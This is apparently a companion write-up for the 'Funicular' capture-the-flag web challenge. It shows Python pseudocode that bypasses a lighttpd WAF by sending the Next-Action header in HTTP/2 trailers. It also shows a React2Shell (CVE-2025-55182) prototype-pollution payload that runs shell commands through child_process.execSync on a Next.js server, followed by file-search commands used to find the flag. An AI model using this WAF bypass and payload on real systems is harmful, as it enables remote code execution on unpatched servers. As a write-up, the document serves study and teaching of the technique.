# Фуникулёр

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1F9C01FB4A0B233D`
> Repository: AirP0WeR/alfactf2026-writeups
> Original path: funicular/README.md
> Source: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/funicular/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Суббота. Вы с коллегами приезжаете на терминал фуникулёра пораньше, надеясь успеть на первый подъём. Но вместо привычной заставки на экране горит дерзкая надпись: «КУРАГУ ДРУЗЬЯМ КУБАНИ». Сотрудники суетятся, кто-то уже грозит «вызвать всех, кого надо», но ждать, пока раскачается расследование инцидента, не входило в ваши планы. Кататься хочется сейчас, так что, похоже, разбираться придётся самим. Исследуйте систему фуникулёра и восстановите штатную работу, запустив скрипт восстановления из бэкапа.

## Concept

Суббота. Вы с коллегами приезжаете на терминал фуникулёра пораньше, надеясь успеть на первый подъём. Но вместо привычной заставки на экране горит дерзкая надпись: «КУРАГУ ДРУЗЬЯМ КУБАНИ». Сотрудники суетятся, кто-то уже грозит «вызвать всех, кого надо», но ждать, пока раскачается расследование инцидента, не входило в ваши планы. Кататься хочется сейчас, так что, похоже, разбираться придётся самим. Исследуйте систему фуникулёра и восстановите штатную работу, запустив скрипт восстановления из бэкапа.

## Objective

Reproduce the documented solution for Фуникулёр and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Обход WAF через HTTP/2 Trailers
- 2. Эксплуатация React2Shell RCE (CVE-2025-55182)
- 3. Обнаружение флага

## Tools

python

## Phases

### analysis: 1. Обход WAF через HTTP/2 Trailers

WAF lighttpd проверял заголовки только в начальном фрейме HEADERS, но не в trailer заголовках, отправляемых после тела запроса. Мы эксплуатировали это:

```python
# Отправляем заголовки без Next-Action
header_block = encode_headers([
    (":method", "POST"), (":path", "/"), 
    ("trailer", "next-action")  # Объявляем trailer
])
send_headers_frame(NO_END_STREAM)

# Отправляем тело запроса
send_data_frame(NO_END_STREAM)

# Отправляем Next-Action во фрейме trailer (обходит WAF)
trailer_block = encode_headers([("next-action", ACTION_ID)])
send_trailer_headers_frame(END_STREAM)
```

### exploitation: 2. Эксплуатация React2Shell RCE (CVE-2025-55182)

После достижения обхода WAF мы эксплуатировали Next.js Server Action используя React2Shell (CVE-2025-55182), который использует загрязнение прототипов в React Server Components: Payload: 1. Эксплуатирует парсинг RSC протокола React через multipart FormData 2. Внедряет вредоносный JavaScript через поле _prefix 3. Использует загрязнение прототипов (proto) для эскалации контекста выполнения 4. Выполняет произвольные команды через child_process.execSync 5. Возвращает результат через ошибку NEXT_REDI

```javascript
// Payload загрязнения прототипов в multipart FormData
{
    "then": "$1:__proto__:then",
    "status": "resolved_model", 
    "reason": -1,
    "value": "{\\"then\\":\\"$B1337\\"}",
    "_response": {
        "_prefix": "var res=process.mainModule.require('child_process').execSync('cmd').toString('base64'); throw Object.assign(new Error('NEXT_REDIRECT'), {digest:`NEXT_REDIRECT;push;/login?a=${res};307;`});",
        "_chunks": "$Q2",
        "_formData": {"get": "$1:constructor:constructor"}
    }
}
```

### analysis: 3. Обнаружение флага

После достижения RCE мы исследовали файловую систему и нашли флаг в системе восстановления из бэкапа: Флаг: <REDACTED_FLAG> Название флага символично — "trailers reach react and the funicular runs again" — отсылает к тому, как HTTP/2 trailers обошли WAF, чтобы достичь React компонентов для RCE, что позволило восстановить систему фуникулёра.

```bash
# Найдены файлы системы бэкапа
ls -la /opt/funicular/
find / -name "*flag*" -type f 2>/dev/null

# Флаг найден в квитанции восстановления
cat /opt/funicular/archive/WO-17-04.receipt
```

## Source

- Repository: `AirP0WeR/alfactf2026-writeups`
- Path: `funicular/README.md`
- Commit: `102afb85e54e110ec842c864da9b7dbde45dfe9f`
- URL: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/funicular/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
